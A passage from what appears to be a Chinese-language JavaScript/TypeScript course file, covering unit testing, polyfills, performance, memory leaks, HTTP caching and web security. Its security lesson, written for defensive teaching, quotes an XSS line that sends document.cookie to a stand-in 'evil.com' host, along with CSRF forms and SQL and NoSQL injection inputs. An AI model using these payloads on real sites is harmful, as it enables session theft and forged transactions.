//     expect(parseQueryString('name=张三')).toEqual({ name: '张三' })
//   })
//   it('应正确解析多参数', () => {
//     expect(parseQueryString('a=1&b=2&c=3'))
//       .toEqual({ a: '1', b: '2', c: '3' })
//   })
//   it('空字符串返回空对象', () => {
//     expect(parseQueryString('')).toEqual({})
//   })
// })


// ═══ ⑤ 常用断言方法 ═══
// expect(x).toBe(y)          // 严格相等 ===
// expect(x).toEqual(y)       // 深度相等（对象/数组）
// expect(x).toBeTruthy()     // 真值
// expect(x).toBeFalsy()      // 假值
// expect(x).toBeNull()       // null
// expect(x).toBeUndefined()  // undefined
// expect(x).toContain('a')   // 数组/字符串包含
// expect(x).toHaveLength(3)  // 长度检查
// expect(x).toThrow('error') // 是否抛出异常
// expect(x).toBeTypeOf('string')  // 类型检查
// expect(fn).toHaveBeenCalled()   // 函数是否被调用
// expect(fn).toHaveBeenCalledWith(arg) // 调用参数

// ═══ ⑥ TDD 测试驱动开发流程 ═══
// 1. RED:   先写测试 → 运行 → 失败（因为功能还没写）
// 2. GREEN: 写最小代码让测试通过
// 3. REFACTOR: 重构代码，测试保证不破坏功能
// 优势：每一步都有明确目标，减少过度设计

console.log('✅ 11.5 单元测试基础完成')`

const codeS11_6 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  11.6 浏览器兼容处理 — polyfill / core-js / browserslist        ║
 * ║  让现代 JS 运行在老旧浏览器上                                   ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ ① 兼容性问题本质 ═══
// 你用 ES2023 的 toSorted() → 用户还在用 Chrome 80（不支持）
// → 代码报错，页面白屏 💥
//
// 解决方案：
// ① Polyfill（垫片）：补充缺失的 API（如 Promise / Array.prototype.at）
// ② Transpile（转译）：新语法转旧语法（如 const → var, 箭头 → function）
//    Vite 中 esbuild/Rollup 已自动处理转译


// ═══ ② core-js — 最完整的 polyfill 库 ═══
// core-js 提供了几乎所有 ES2015+ API 的 polyfill 实现
//
// ── 按需引入（推荐） ──
// import 'core-js/actual/array/to-sorted'    // 只引入需要的
// import 'core-js/actual/promise/with-resolvers'
// import 'core-js/actual/object/group-by'
//
// ── 全局污染式引入 ──
// import 'core-js/actual'  // 引入所有 ES 最新特性（体积大！）
//
// ── 纯净版（不污染全局） ──
// import toSorted from 'core-js-pure/actual/array/to-sorted'
// const arr = toSorted([3, 1, 2])  // 函数式调用

// ═══ ③ browserslist — 声明目标浏览器 ═══
// // package.json 或 .browserslistrc
// {
//   "browserslist": [
//     "> 1%",                // 全球使用率 > 1%
//     "last 2 versions",     // 每个浏览器最近 2 个版本
//     "not dead",            // 排除已停止维护的浏览器
//     "not ie 11"            // 排除 IE11
//   ]
// }
//
// ── 常用查询规则 ──
// 按使用率:    > 1%, > 0.5% in CN
// 按版本:      last 2 versions, last 1 chrome versions
// 按市场:      > 0.2% in my stats
// 排除:        not dead, not ie 11, not op_mini all
//
// ── 查看匹配的浏览器列表 ──
// npx browserslist "> 1%, last 2 versions"


// ═══ ④ Vite 中的兼容策略 ═══
// vite.config.ts 中配置 @vitejs/plugin-legacy
//
// npm i -D @vitejs/plugin-legacy terser
//
// import legacy from '@vitejs/plugin-legacy'
//
// export default defineConfig({
//   plugins: [
//     vue(),
//     legacy({
//       targets: ['defaults', 'not IE 11'],
//       // 自动为不支持 ESM 的浏览器添加：
//       // ① SystemJS 加载器
//       // ② core-js polyfill
//       // ③ regenerator-runtime（支持 async/await）
//     })
//   ]
// })

// ═══ ⑤ 不同方案的权衡 ═══
// 方案 1：完全不兼容老旧浏览器
//   → 包体积小，但用户覆盖面窄
//   适用：内部管理系统、只面向 Chrome 的 Electron 应用
//
// 方案 2：@vitejs/plugin-legacy
//   → 自动注入 polyfill，零配置兼容 IE11+
//   → 包体积增大 ~30KB（gzip），多一个 script 标签
//   适用：需要兼容旧浏览器的 To C 应用
//
// 方案 3：手动按需 polyfill
//   → 精确控制，体积最小
//   → 需要了解每个 API 的兼容性
//   适用：对体积有极致要求的项目


// ═══ ⑥ 常用 API 兼容性速查 ═══
//
// 特性                    Chrome Edge  Firefox Safari 需要 polyfill？
// ───────────────────────────────────────────────────────────
// Promise                  33    12     29      7.1    ❌ (基本不需要)
// async/await              55    15     52      10.1   ❌
// Array.prototype.includes 47    14     43      9      ❌
// Optional Chaining ?.     80    80     74      13.1   ⚠️ (老浏览器)
// Nullish Coalescing ??    80    80     72      13.1   ⚠️
// Array.prototype.at()     92    92     90      15.4   ⚠️
// Object.groupBy()         117   117    119     17.4   ✅ 需要
// Promise.withResolvers()  119   119    121     TP     ✅ 需要
// Array.prototype.toSorted()110  110    115     16     ✅ 需要

// ═══ ⑦ 兼容性检查工具 ═══
// caniuse.com      → 查询任何 API 的浏览器支持情况
// browserslist     → 命令行查询你的目标列表
// @mdn/browser-compat-data → MDN 兼容性数据库（编程式查询）

console.log('✅ 11.6 浏览器兼容处理完成')
console.log('✅ 阶段11 工程化体系：模块化 + Git + Vite + ESLint + 测试 + 兼容')`

// ==================== 阶段 12：性能优化 & 安全体系 代码常量 ====================

const codeS12_1 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  12.1 代码层面优化                                            ║
 * ║  循环优化 / DOM 缓存 / 虚拟列表 / 图片懒加载 / 脚本加载        ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ ① 循环优化 ═══

// ❌ 反模式：每次循环都读取 length
for (let i = 0; i < arr.length; i++) { /* ... */ }

// ✅ 缓存 length（大量数据时性能差异显著）
for (let i = 0, len = arr.length; i < len; i++) { /* ... */ }

// ✅ for-of 更简洁（现代引擎对迭代器高度优化）
for (const item of arr) { /* ... */ }

// ⚠️ forEach 不适合大数据（无法提前 break，无返回值）
// ✅ 尽量用 for / for-of / map/filter/reduce 组合

// 循环内避免：
// ❌ 频繁 DOM 操作
for (let i = 0; i < 1000; i++) {
  document.body.innerHTML += '<div>' + i + '</div>'  // 每次触发回流！
}
// ✅ 批量构建 HTML 字符串，一次性插入
let html = ''
for (let i = 0, len = 1000; i < len; i++) {
  html += '<div>' + i + '</div>'
}
document.body.innerHTML = html  // 只回流一次

// ═══ ② DOM 操作缓存 ═══

// ❌ 反模式：重复查询 DOM
document.getElementById('box').style.color = 'red'
document.getElementById('box').style.fontSize = '20px'
document.getElementById('box').style.backgroundColor = 'blue'

// ✅ 缓存 DOM 引用
const box = document.getElementById('box')
box.style.color = 'red'
box.style.fontSize = '20px'
box.style.backgroundColor = 'blue'

// ═══ ③ 文档片段（批量 DOM 插入优化） ═══
// react/vue 内部都使用这种模式

// ❌ 循环中逐个插入 → 多次回流
const list = document.getElementById('list')
for (let i = 0; i < 100; i++) {
  const li = document.createElement('li')
  li.textContent = 'Item ' + i
  list.appendChild(li)  // 每次触发回流！
}

// ✅ 使用 DocumentFragment → 一次性插入
const fragment = document.createDocumentFragment()
for (let i = 0, len = 100; i < len; i++) {
  const li = document.createElement('li')
  li.textContent = 'Item ' + i
  fragment.appendChild(li)  // 不触发回流（fragment 不在真实 DOM 树中）
}
list.appendChild(fragment)  // 只回流一次！

// ═══ ④ 事件委托（减少监听器数量） ═══

// ❌ 给每个子元素都绑定事件
// document.querySelectorAll('li').forEach(li => {
//   li.addEventListener('click', handleClick)
// })

// ✅ 事件委托：只在父元素绑定一次
document.getElementById('list').addEventListener('click', (e) => {
  if (e.target.tagName === 'LI') {
    console.log('点击了：', e.target.textContent)
  }
})
// 好处：(1) 内存占用小 (2) 动态新增子元素自动生效 (3) 无需手动解绑

// ═══ ⑤ 虚拟列表原理 ═══

// 场景：渲染 10000 条数据 → 创建 10000 个 DOM 节点 → 页面卡死

/*
 * 虚拟列表核心思路（3 步精简版）：
 *
 * ┌─────────────────────────────────────────┐
 * │  scrollTop = 0                           │ ← 滚动偏移量
 * │  ┌─────────────────────────────┐         │
 * │  │ item 0 (实际渲染)            │         │ ← visibleStartIndex
 * │  │ item 1                      │         │
 * │  │ item 2                      │         │
 * │  └─────────────────────────────┘         │
 * │  (占位高度 = 总条数 × 行高)               │
 * │                                         │
 * │  scrollTop = 行高 × 可见起始 index        │
 * └─────────────────────────────────────────┘
 *
 * 1. 只渲染可视区域的 DOM（通常 10~20 个），而非 10000 个
 * 2. 用一个大占位 div（height = totalCount × itemHeight）撑开滚动条
 * 3. 监听 scroll 事件，动态计算 startIndex，切到对应数据的 DOM
 */

// 简易虚拟列表实现思路（伪代码）
/*
function VirtualList({ items, itemHeight, containerHeight }) {
  const totalHeight = items.length * itemHeight               // 占位总高度
  const visibleCount = Math.ceil(containerHeight / itemHeight) // 可见条数
  const [scrollTop, setScrollTop] = useState(0)
  
  const startIndex = Math.floor(scrollTop / itemHeight)       // 起始索引
  const endIndex = Math.min(startIndex + visibleCount + 2, items.length)  // 结尾多渲染 2 条做缓冲
  const visibleItems = items.slice(startIndex, endIndex)
  const offsetY = startIndex * itemHeight                     // 偏移量（position 用）
  
  return (
    <div style={{ height: totalHeight, position: 'relative', overflow: 'auto' }}
         onScroll={(e) => setScrollTop(e.target.scrollTop)}>
      <div style={{ transform: 'translateY(' + offsetY + 'px)' }}>
        {visibleItems.map((item, i) => <div key={startIndex + i} style={{ height: itemHeight }}>{item}</div>)}
      </div>
    </div>
  )
}

// Vue 3 中可用 useVirtualList（来自 VueUse）
// import { useVirtualList } from '@vueuse/core'
*/

// ═══ ⑥ 图片懒加载 ═══

// 传统方式：一次性加载全部图片 → 浪费带宽、拖慢首屏
// 懒加载：只加载视口内的图片，滚动到再加载

// 方式一：原生 loading="lazy"（最简单，Chrome 77+）
// <img src="photo.jpg" loading="lazy" alt="..." />

// 方式二：Intersection Observer（更灵活，兼容性好）
/*
const images = document.querySelectorAll('img[data-src]')
const observer = new IntersectionObserver((entries) => {
  entries.forEach(entry => {
    if (entry.isIntersecting) {
      const img = entry.target as HTMLImageElement
      img.src = img.dataset.src!          // 真正加载图片
      img.removeAttribute('data-src')
      observer.unobserve(img)             // 加载完后取消观察
    }
  })
}, { rootMargin: '50px' })               // 提前 50px 开始加载

images.forEach(img => observer.observe(img))
*/

// ═══ ⑦ 脚本加载优化 ═══

// 回顾 1.1 中的 <script> 属性（详细表格见 1.1-⑤）
// 生产环境最佳实践：
//   <script type="module" src="app.js"><\/script>    ← 默认 defer 行为
//   <script async src="analytics.js"><\/script>      ← 独立分析脚本
//   关键 CSS inline 在 <head> 中（首屏最快）

// ═══ ⑧ 其他代码层面优化 ═══

// 1. 减少重排（Reflow）和重绘（Repaint）
//    - 批量修改样式：用 cssText 或 classList
//    - 读取 offsetHeight 等属性会强制同步重排 → 先读后写（读写分离）
//    - 动画用 transform/opacity（只触发 composite，不触发布局）

// 2. 避免内存泄漏
//    - 全局变量（慎用）
//    - 未清除的定时器/事件监听器（组件卸载时清理）
//    - 脱离 DOM 树的引用（detached DOM）

// 3. Web Worker 处理密集计算（不阻塞主线程）
//    const worker = new Worker('heavy-task.js')
//    worker.postMessage(data)
//    worker.onmessage = (e) => { console.log('结果:', e.data) }

console.log('✅ 12.1 代码层面优化完成')`

const codeS12_2 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  12.2 内存优化 — Chrome DevTools Memory 面板                  ║
 * ║  堆快照分析 / 内存泄漏定位 / GC 原理                          ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ ① JS 内存生命周期 ═══

// 分配 → 使用 → 释放（GC 自动回收）
//   分配：let obj = { name: 'test' }   // 在堆内存中分配空间
//   使用：console.log(obj.name)        // 读写操作
//   释放：obj = null                   // 解除引用，等待 GC 回收

// ═══ ② V8 内存结构 ═══

/*
 * ┌────────────────────────────────────────────┐
 * │              堆内存 (Heap)                  │
 * │  ┌──────────┐  ┌─────────────────────────┐ │
 * │  │ 新生代    │  │  老生代                   │ │
 * │  │ (New)    │  │  (Old)                    │ │
 * │  │ 1-8 MB   │  │  存放长期对象              │ │
 * │  │ Scavenge │  │  Mark-Sweep & Mark-Compact │ │
 * │  │ 快速回收  │  │  完整 GC（较慢）           │ │
 * │  └──────────┘  └─────────────────────────┘ │
 * └────────────────────────────────────────────┘
 *
 * 新生代：from-space ↔ to-space 复制算法（存活对象复制到另一边）
 *         经历两次 Scavenge 仍存活 → 晋升到老生代
 *
 * 老生代：标记-清除（Mark-Sweep）+ 标记-整理（Mark-Compact）
 *         - 标记阶段：从根对象（Root）出发，标记所有可达对象
 *         - 清除阶段：回收未标记的内存
 *         - 整理阶段：移动存活对象，消除内存碎片
 */

// ═══ ③ 常见内存泄漏场景 ═══

// 场景 1：意外全局变量
function leak1() {
  bar = 'this is a global leak'  // ❌ 未用 var/let/const，挂到 window
  this.name = 'global'           // ❌ 非严格模式 this → window
}
// ✅ 修复：'use strict' + 始终用 let/const

// 场景 2：被遗忘的定时器
let data = { huge: new Array(1000000) }
const timer = setInterval(() => {
  console.log(data.huge.length)  // ❌ data 永远无法被 GC（定时器还在引用）
}, 1000)
// ✅ 修复：clearInterval(timer) + data = null

// 场景 3：脱离 DOM 树的引用（detached DOM）
const elements = {
  button: document.getElementById('myBtn'),  // DOM 引用
  text: document.getElementById('myText')     // DOM 引用
}
document.body.removeChild(elements.button)    // ❌ 从 DOM 移除，但 JS 还在引用！
// 即使元素从页面消失，内存也不会释放
// ✅ 修复：elements.button = null

// 场景 4：闭包陷阱
function createLeak() {
  const largeData = new Array(1000000)  // 大数组
  return function() {
    console.log(largeData.length)        // ❌ 闭包引用 largeData → 无法 GC
  }
}
const fn = createLeak()  // largeData 永不释放（直到 fn = null）

// ✅ 修复：
function createNoLeak() {
  const largeData = new Array(1000000)
  const len = largeData.length  // 只保留需要的值
  return function() {
    console.log(len)            // 不引用 largeData → 可被 GC
  }
}

// 场景 5：事件监听器未清理
// Vue/React 组件生命周期：
//   mounted: window.addEventListener('resize', handler)
//   unmounted: window.removeEventListener('resize', handler)  // ✅ 必须清理！

// 场景 6：Map/Set 强引用
const map = new Map()
let obj = { data: new Array(1000000) }
map.set(obj, 'cached')
obj = null  // ❌ 对象仍被 map 引用，不会 GC
// ✅ 用 WeakMap（键是弱引用）：
const weakMap = new WeakMap()
let wObj = { data: new Array(1000000) }
weakMap.set(wObj, 'cached')
wObj = null  // ✅ 对象被 GC 后，WeakMap 中的键自动消失

// ═══ ④ Chrome DevTools Memory 排查实战 ═══

/*
 * F12 → Memory 面板 → 三种分析模式：
 *
 * 1️⃣ Heap Snapshot（堆快照）
 *    用法：拍照 → 操作 → 再拍照 → 对比（Comparison 视图）
 *    看 "Delta" 列 → 哪些对象数量/大小增加了
 *    ★ 关注：detached DOM tree、closure、array
 *
 * 2️⃣ Allocation instrumentation on timeline（分配时间线）
 *    用法：开始录制 → 执行操作 → 停止录制 → 查看柱状图
 *    蓝色柱 = 新分配内存，灰色 = 已回收
 *    ★ 蓝色柱持续增长不回落 = 内存泄漏
 *
 * 3️⃣ Allocation sampling（分配采样）
 *    用法：开始录制 → 操作 → 停止 → 按函数查看内存分配
 *    ★ 找到内存分配最多的函数
 *
 * ── 内存泄漏排查步骤 ──
 * ① 打开 Memory 面板，拍一次堆快照（Snapshot 1）
 * ② 执行可疑操作（如来回切页面、反复打开弹窗）
 * ③ 拍第二次堆快照（Snapshot 2）
 * ④ 切换视图为 "Comparison"，看 Delta（增量）
 * ⑤ 按 Shallow Size 排序 → 找异常增长的对象
 * ⑥ 点开对象树，追溯引用链 → 找到谁在持有这些对象
 * ⑦ 定位代码 → 解除引用
 *
 * ── Performance 面板辅助 ──
 * F12 → Performance → 录制 → 勾选 Memory 复选框
 * 观察 JS Heap 折线图：
 *   - 锯齿状：正常（GC 定期在工作）
 *   - 持续上升不走下：内存泄漏
 */

// ═══ ⑤ Vue 中常见内存泄漏 ═══

// 1. 全局事件未清理（最常见！）
//    mounted: window.addEventListener('resize', ...)
//    unmounted: window.removeEventListener('resize', ...)

// 2. 定时器未清理
//    mounted: this.timer = setInterval(...)
//    unmounted: clearInterval(this.timer)

// 3. 第三方库实例未销毁
//    ECharts: chart.dispose()
//    Swiper: swiper.destroy()

// 4. KeepAlive 缓存的组件（注意 activated/deactivated 生命周期）

console.log('✅ 12.2 内存优化完成')`

const codeS12_3 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  12.3 网络优化                                                ║
 * ║  请求合并 / 防抖 / HTTP 缓存（强缓存 + 协商缓存）              ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ ① 请求合并 ═══

// 问题：短时间内大量请求 → 浏览器并发限制（同源 6 个）+ 服务器压力

// 方式一：防抖（debounce）— 搜索框输入
// 用户输入 "hello" → 触发 5 次 → 只发一次请求（停止输入 300ms 后）
function debounce<T extends (...args: any[]) => any>(fn: T, delay: number) {
  let timer: ReturnType<typeof setTimeout>
  return (...args: Parameters<T>) => {
    clearTimeout(timer)
    timer = setTimeout(() => fn(...args), delay)
  }
}

// 使用示例
const searchAPI = (keyword: string) => fetch('/api/search?q=' + keyword)
const debouncedSearch = debounce(searchAPI, 300)
// input.oninput = () => debouncedSearch(input.value)

// 方式二：节流（throttle）— 滚动/拖拽事件
// 不管触发多少次，固定间隔最多执行一次
function throttle<T extends (...args: any[]) => any>(fn: T, interval: number) {
  let lastTime = 0
  return (...args: Parameters<T>) => {
    const now = Date.now()
    if (now - lastTime >= interval) {
      lastTime = now
      fn(...args)
    }
  }
}

// 方式三：批量请求合并 — 多个独立请求合并为一个
// 场景：页面同时需要 user/order/product 信息
// ❌ 发送 3 次请求
// GET /api/user/1
// GET /api/order/1
// GET /api/product/1
// ✅ 后端支持批量接口：
// POST /api/batch  body: { requests: [...] }
// ✅ 或 前端使用 GraphQL

// 方式四：请求缓存（SWR 模式）
const cache = new Map<string, { data: any; timestamp: number }>()
const cacheTTL = 5000  // 5 秒过期

async function fetchWithCache(url: string) {
  const cached = cache.get(url)
  if (cached && Date.now() - cached.timestamp < cacheTTL) {
    return cached.data  // 命中缓存，不发请求
  }
  const res = await fetch(url)
  const data = await res.json()
  cache.set(url, { data, timestamp: Date.now() })
  return data
}

// ═══ ② HTTP 缓存策略详解 ═══

/*
 * 浏览器 HTTP 缓存两大机制：
 *
 * ┌─────────────────────────────────────────────────────────────┐
 * │                    浏览器缓存决策流程                         │
 * ├─────────────────────────────────────────────────────────────┤
 * │  请求资源                                                    │
 * │    ↓                                                        │
 * │  检查强缓存 (Cache-Control / Expires)                         │
 * │    ↓ 命中 → 返回 200 (from disk/memory cache)，不发请求        │
 * │    ↓ 未命中                                                   │
 * │  发起请求 → 服务器返回 304 或 200                              │
 * │    ↓                                                        │
 * │  检查协商缓存 (ETag / Last-Modified)                          │
 * │    ↓ 未修改 → 返回 304 Not Modified，用本地缓存                │
 * │    ↓ 已修改 → 返回 200 + 新内容                                │
 * └─────────────────────────────────────────────────────────────┘
 */

// ─── 强缓存（不发请求，200 from cache）───

// 1. Cache-Control（HTTP/1.1，推荐）
// Cache-Control: max-age=31536000        ← 秒，一年
// Cache-Control: no-cache                 ← 不用强缓存，每次都验证
// Cache-Control: no-store                 ← 完全不缓存
// Cache-Control: public                   ← 可被任何缓存（CDN、代理）
// Cache-Control: private                  ← 仅浏览器缓存（默认）
// Cache-Control: immutable                ← 资源永不变化（指纹文件名）

// 2. Expires（HTTP/1.0，备用方案）
// Expires: Wed, 21 Oct 2026 07:28:00 GMT  ← 绝对时间（时钟不同步风险）

// 3. 最佳实践：文件名 + 内容指纹（hash）
//   main.a3f8b2c.js    → Cache-Control: max-age=31536000, immutable
//   index.html         → Cache-Control: no-cache（入口文件必须验证）
//   改了内容 → 文件名变化 → 天然缓存失效

// ─── 协商缓存（发请求，304 Not Modified）───

// 1. ETag / If-None-Match（推荐，精确）
// 服务器响应头：ETag: "abc123"（文件内容 hash）
// 下次请求头：If-None-Match: "abc123"
// 服务器对比：相同 → 304，不同 → 200 + 新 ETag

// 2. Last-Modified / If-Modified-Since（时间戳，秒级精度）
// 服务器响应头：Last-Modified: Tue, 28 Jul 2026 10:00:00 GMT
// 下次请求头：If-Modified-Since: Tue, 28 Jul 2026 10:00:00 GMT
// 问题：(1) 秒级精度不够 (2) 文件内容未变但时间变了

// ─── Nginx 缓存配置示例 ───
/*
location /static/ {
  expires 1y;                    # 强缓存一年
  add_header Cache-Control "public, immutable";
}

location /api/ {
  expires -1;                    # 不缓存
  add_header Cache-Control "no-store";
}

location ~ \\.(html)$ {
  expires -1;                    # HTML 不缓存
  add_header Cache-Control "no-cache";
}
*/

// ─── 缓存策略速查 ───
//   类型       │ 策略        │ 请求次数 │ 状态码
//  ───────────┼────────────┼─────────┼───────────
//   强缓存      │ max-age    │   0 次   │ 200 (cache)
//   协商缓存     │ ETag       │   1 次   │ 304
//   不缓存       │ no-store   │   1 次   │ 200
//   CDN 缓存    │ CDN-Cache  │   0 次   │ 200 (edge)

// ═══ ③ 其他网络优化策略 ═══

// 1. 资源预加载 & 预连接
// <link rel="preload" href="font.woff2" as="font" crossorigin>  ← 关键资源预加载
// <link rel="preconnect" href="https://api.example.com">       ← DNS + TCP + TLS 预连接
// <link rel="dns-prefetch" href="https://cdn.example.com">     ← 仅 DNS 预解析
// <link rel="prefetch" href="next-page.js">                    ← 下一页资源（空闲时）

// 2. CDN 加速
//    就近访问、负载均衡、抗 DDoS
//    静态资源（JS/CSS/图片/字体）上 CDN

// 3. Gzip / Brotli 压缩
//    Nginx: gzip on; gzip_types text/plain application/javascript text/css;
//    Brotli: 比 Gzip 压缩率高 20%（HTTPS only）

// 4. HTTP/2 多路复用
//    一个 TCP 连接上并行传输多个请求（无需域名分片）
//    服务端推送（Server Push）

// 5. 图片优化
//    WebP → 更小；AVIF → 更小但兼容性差
//    <picture> 标签提供降级方案
//    响应式图片：srcset + sizes

// 6. 接口数据优化
//    JSON 压缩（去掉不必要字段）、分页加载
//    增量更新（只传变化数据）

console.log('✅ 12.3 网络优化完成')`

const codeS12_4 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  12.4 JS 安全问题                                             ║
 * ║  XSS / CSRF / 注入攻击 / 代码执行 / eval 隐患                 ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ ① XSS（跨站脚本攻击）Cross-Site Scripting ═══

// 攻击者将恶意脚本注入被其他用户浏览的页面

// ── 反射型 XSS ──
// URL 参数直接渲染到页面：
// https://site.com/search?q=<script>alert('XSS')<\/script>
// 如果后端不做任何处理就返回搜索关键词 → 脚本执行！

// ── 存储型 XSS（危害最大！）──
// 攻击者提交恶意脚本到数据库（如评论、昵称）
// 其他用户访问时从数据库读取并渲染 → 脚本在所有用户浏览器执行
// 案例：论坛留言 <!-- <script>fetch('https:\/\/evil.com\/steal?cookie='+document.cookie)<\/script> -->

// ── DOM 型 XSS ──
// 纯前端造成的 XSS
// ❌ 危险操作：
element.innerHTML = userInput           // 用户输入直接设 innerHTML
document.write(userInput)               // 直接写入文档
eval(userInput)                         // 执行用户输入字符串
// location.href = userInput            // 跳转到 javascript: 协议
setTimeout('alert(' + userInput + ')')  // 字符串形式 setTimeout

// ✅ 防御措施：
// 1. 输出编码（最关键！）
function escapeHtml(str: string): string {
  const map: Record<string, string> = {
    '&': '&amp;',
    '<': '&lt;',
    '>': '&gt;',
    '"': '&quot;',
    "'": '&#x27;',
    '/': '&#x2F;',
  }
  return str.replace(/[&<>"'/]/g, (ch) => map[ch])
}
// Vue/React 默认会转义 {{ }} 和 JSX {}，所以模板语法天然安全
// ❌ 但 v-html / dangerouslySetInnerHTML 不安全！

// 2. CSP（内容安全策略）— HTTP 头配置
// Content-Security-Policy: default-src 'self'; script-src 'self' https://cdn.example.com
// 作用：浏览器只允许加载白名单来源的资源
// 禁止内联脚本（除非 'unsafe-inline'）
// 禁止 eval（除非 'unsafe-eval'）

// 3. HttpOnly Cookie
// Set-Cookie: sessionId=abc123; HttpOnly; Secure; SameSite=Strict
// HttpOnly → JS 无法通过 document.cookie 读取（防注入脚本窃取）

// 4. 输入验证 + 输出编码（双重防护）
// 输入：白名单校验（允许什么，而非拒绝什么）
// 输出：根据上下文编码（HTML / JS / CSS / URL 编码方式都不同）

// ═══ ② CSRF（跨站请求伪造）Cross-Site Request Forgery ═══

// 攻击原理：
// 1. 用户登录 bank.com（获得认证 Cookie）
// 2. 用户访问 evil.com（恶意网站）
// 3. evil.com 页面发起请求到 bank.com/transfer?to=hacker&amount=10000
// 4. 浏览器自动携带 bank.com 的 Cookie → 请求被认为是用户本人发起的！

// 攻击方式：
// <img src="https://bank.com/transfer?to=hacker&amount=10000" />
// <form action="https://bank.com/transfer" method="POST" target="hidden-iframe">
//   <input name="to" value="hacker" />
//   <input name="amount" value="10000" />
// </form>

// ✅ 防御措施：

// 1. CSRF Token（最经典）
// 后端生成随机 Token → 放入表单隐藏字段/请求头
// <input type="hidden" name="csrf_token" value="随机token" />
// 攻击者无法获取这个 Token（同源策略阻止读取其他域的内容）

// 2. SameSite Cookie 属性
// Set-Cookie: session=xxx; SameSite=Strict     ← 任何跨站请求都不带 Cookie（最严）
// Set-Cookie: session=xxx; SameSite=Lax        ← 仅顶级导航（GET）带 Cookie（推荐）
// Set-Cookie: session=xxx; SameSite=None        ← 所有请求都带（必须同时设 Secure）

// 3. 验证 Referer / Origin 请求头
// 检查请求来源是否是自己的域名

// 4. 敏感操作二次验证（输入密码/验证码）

// ═══ ③ 注入攻击 ═══

// SQL 注入（Node.js 中如果拼接 SQL 字符串）
// ❌ 危险：
const userId = "1 OR 1=1"  // 攻击者输入
const sql = "SELECT * FROM users WHERE id = " + userId  // 永远返回所有用户！
// ✅ 防御：永远用参数化查询（Prepared Statement）
// db.query('SELECT * FROM users WHERE id = ?', [userId])

// NoSQL 注入（MongoDB）
// ❌ 危险：req.body.username = { "$ne": "" }   // $ne = not equal
// db.collection.find({ username: req.body.username })  // 查到所有用户！
// ✅ 防御：校验输入类型（typeof username !== 'string' → 拒绝）

// ═══ ④ 代码执行 / eval 风险 ═══

// eval() — 禁止使用！
// ❌ 原因：
//   1. 任意代码执行 → 攻击者可注入恶意逻辑
//   2. 作用域污染 → 能访问和修改局部/全局变量
//   3. 性能极差 → JS 引擎无法优化 eval 中的代码
//   4. CSP 策略通常禁止 eval

// ❌ 永远不要这样写：
// eval('var result = ' + userInput)         // 用户可以执行任意 JS！
// new Function('return ' + userInput)()      // 同样危险！
// setTimeout('doSomething(' + x + ')', 100)  // 字符串形式隐式 eval

// ✅ 替代方案：
// 1. JSON.parse() 代替 eval() 解析 JSON
// 2. 用对象属性访问代替动态变量名：obj[key] 而不是 eval('obj.'+key)
// 3. 复杂动态逻辑用策略模式（Map 映射代替 if/else 字符串拼接）

// ═══ ⑤ 其他安全注意事项 ═══

// 1. 敏感信息保护
// ❌ 任何前端代码中的 API Key / 密钥 都不是秘密！
// ✅ 密钥必须放后端，敏感 API 需要鉴权中间件

// 2. HTTPS 强制（HSTS）
// Strict-Transport-Security: max-age=31536000; includeSubDomains
// 强制浏览器只能通过 HTTPS 访问

// 3. 第三方依赖安全
// npm audit → 检查已知漏洞
// 定期更新依赖
// 最小化依赖数量

// 4. iframe 安全
// <iframe sandbox="allow-scripts allow-same-origin" ...>
// sandbox 限制 iframe 的能力（默认最严格）

// 5. 前端安全能力总结（自检清单）
// ✅ XSS：输出编码 + CSP + HttpOnly Cookie          ← 最重要
// ✅ CSRF：Token + SameSite Cookie + Referer 检查
// ✅ 注入：参数化查询 + 输入类型校验
// ✅ eval：禁止使用，用 JSON.parse / 策略模式代替
// ✅ 传输：HTTPS + HSTS
// ✅ 依赖：npm audit + 定期更新
// ✅ 敏感数据：不在前端硬编码密钥

console.log('✅ 12.4 JS 安全问题完成')
console.log('✅ 阶段12 性能优化 & 内存排查 & 安全体系（4天）')`

// ==================== 阶段 13：全栈综合实战 代码常量 ====================

const codeS13_1 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  阶段 13 — 全栈综合实战项目（终极验收，7～10 天）              ║
 * ║  一个前端 + 一个后端，联动跑通全栈流程                         ║
 * ╚═══════════════════════════════════════════════════════════════╝
 *
 * 📌 项目一：客户端 — TS7 + Vite 企业级管理系统基座
 *    访问地址：http://localhost:3000/project/enterprise-admin
 *
 * 📌 项目二：服务端 — Node + 原生 http 搭建后端接口服务
 *    访问地址：http://localhost:3000/project/node-api-server
 *
 * ═══════════════════════════════════════════════════════════════
 */

/* ─── 整体架构图 ───

 *   ┌──────────────────────────────────────────────────────┐
 *   │                    浏览器 (Browser)                    │
 *   │  ┌────────────────────────────────────────────────┐  │
 *   │  │  客户端 SPA (Vite + TS7)                        │  │
 *   │  │  · 登录鉴权（token 管理）                        │  │
 *   │  │  · 哈希路由（dashboard / users / products）     │  │
 *   │  │  · 手写表格 / 分页 / 弹窗组件                    │  │
 *   │  │  · 统一 axios 请求封装 + 拦截器                  │  │
 *   │  │  · 类型化 localStorage 封装                      │  │
 *   │  └─────────────────┬──────────────────────────────┘  │
 *   └────────────────────┼──────────────────────────────────┘
 *                        │ HTTP (JSON)
 *                        │  /api/login
 *                        │  /api/users (CRUD)
 *                        │  /api/products (CRUD)
 *   ┌────────────────────┼──────────────────────────────────┐
 *   │                    │  Node.js 服务端                    │
 *   │  ┌─────────────────┴────────────────────────────────┐ │
 *   │  │  原生 http 模块 API Server                        │ │
 *   │  │  · 路由分发（URL → handler）                      │ │
 *   │  │  · 请求体 JSON 解析                               │ │
 *   │  │  · CORS 跨域中间件                                │ │
 *   │  │  · JWT 鉴权中间件                                 │ │
 *   │  │  · JSON 文件数据持久化                            │ │
 *   │  │  · 统一响应格式 {code, data, message}             │ │
 *   │  └──────────────────┬───────────────────────────────┘ │
 *   │                     │  fs.readFile / fs.writeFile       │
 *   │  ┌──────────────────┴───────────────────────────────┐ │
 *   │  │  data/users.json   data/products.json             │ │
